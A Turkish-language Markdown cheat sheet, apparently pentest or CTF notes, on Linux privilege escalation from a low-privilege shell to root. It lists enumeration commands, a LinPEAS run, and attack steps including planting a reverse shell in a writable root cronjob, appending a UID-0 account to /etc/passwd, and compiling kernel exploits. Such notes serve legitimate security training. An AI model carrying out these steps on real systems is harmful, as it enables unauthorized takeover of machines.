# 🐧 Linux Yetki Yükseltme (Privilege Escalation)

**Amaç:** Sisteme düşük yetkili bir kullanıcı (`www-data`, `user` vb.) olarak girdikten sonra sistemdeki yapılandırma hatalarını kullanarak `root` yetkisine ulaşmak.

---

## 1. İlk Kontrol Listesi (Manuel Keşif)

Sisteme girer girmez sırasıyla çalıştırılması gereken altın komutlar:

```bash
# 1. Mevcut kullanıcının şifresiz veya şifreli çalıştırabildiği sudo komutları
sudo -l

# 2. Root yetkisiyle çalışan SUID bitine sahip dosyaları bulma
find / -perm -u=s -type f 2>/dev/null

# 3. Sistemdeki zamanlanmış görevleri (Cronjobs) ve izinlerini inceleme
cat /etc/crontab
ls -la /etc/cron.*

# 4. Yazılabilir (Writable) kritik sistem dosyaları var mı? (Örn: /etc/passwd)
ls -la /etc/passwd /etc/shadow
```

> [!TIP]
> **GTFOBins Kuralı:** `sudo -l` veya SUID taramasında `find`, `vim`, `nano`, `python3`, `less`, `awk` veya `tar` gibi standart bir Linux aracı görürsen hemen **[gtfobins.github.io](https://gtfobins.github.io/)** sitesine girip o aracın `root` kabuğu açma tek satırlığını al.

---

## 2. Otomatik Tarama Aracı (LinPEAS)

Sistemdeki tüm zafiyet vektörlerini (Kernel, SUID, Cron, şifre barındıran dosyalar, servisler) tek seferde tarar ve kırmızı/sarı renklerle vurgular.

```bash
# Hedef makinede LinPEAS çalıştırma ve çıktıyı okunabilir şekilde inceleme
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_sonuc.txt
```
*(İpucu: Çıktıda **Kırmızı/Sarı** zeminli satırlar %99 ihtimalle doğrudan `root` olma yoludur.)*

---

## 3. Yaygın Linux PrivEsc Senaryoları

* **Cronjob İstismarı:** `root` tarafından her dakika çalıştırılan ama bizim yazma yetkimiz (`rwx`) olan bir `.sh` dosyası varsa, içine ters kabuk (Reverse Shell) ekleyerek `root` bağlantısı alabiliriz.
* **`/etc/passwd` Yazma Yetkisi:** Dosyaya yazma yetkimiz varsa kendi oluşturduğumuz şifreli parolayla (`openssl passwd -1 123456`) yeni bir `root` kullanıcısı satırı ekleyebiliriz:
  ```bash
  echo 'yeniroot:$1$xyz$hashdegeri:0:0:root:/root:/bin/bash' >> /etc/passwd
  su yeniroot
  ```
* **Kernel Exploitleri:** `uname -a` ile çekirdek sürümü çok eskiyse (Örn: DirtyCow, PwnKit) ilgili C exploit'i derlenip çalıştırılır.